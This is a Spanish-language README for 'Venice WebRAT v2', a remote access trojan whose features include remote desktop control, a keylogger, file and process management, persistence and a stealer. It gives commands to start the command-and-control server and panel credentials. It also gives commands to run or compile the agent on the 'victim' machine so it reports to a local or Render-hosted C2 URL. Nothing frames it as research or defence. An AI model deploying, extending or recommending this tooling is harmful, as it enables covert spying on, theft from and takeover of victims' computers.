# Venice WebRAT v2

RAT web con remote desktop (mouse/teclado), keylogger, file manager, gestor de
procesos, portapapeles, ventanas, persistencia y stealer.

## Local
    python -m venv venv && source venv/bin/activate
    pip install -r requirements.txt
    uvicorn app.main:app --reload

Usuario: op_9c4f1a7b  /  Password: Nq7vR2mZ-pL4xTb9Wk3Y

Agente (en la victima, Windows):
    cd agent && pip install -r requirements.txt
    C2_URL=http://127.0.0.1:8000 AGENT_TOKEN=aT7f3c9e1b5d8f2a4c6e9b1d3f5a7c8e9b0d2f4a6c8e0b1d python agent.py

## Deploy en Render
1. Subir el repo a GitHub.
2. Render -> New -> Blueprint -> elegir el repo (usa render.yaml).
3. Entrar al panel con las credenciales.
4. En la victima: C2_URL=https://TU-APP.onrender.com AGENT_TOKEN=aT7f3c9e1b5d8f2a4c6e9b1d3f5a7c8e9b0d2f4a6c8e0b1d python agent.py
   o compilar con agent/build_exe.bat.

## Notas
- Sin DATABASE_URL la SQLite se borra en cada redeploy (Render free no tiene disco).
- El free duerme a los 15 min sin trafico; el heartbeat del agente lo mantiene despierto.
- El keylogger y el control de input son solo Windows.
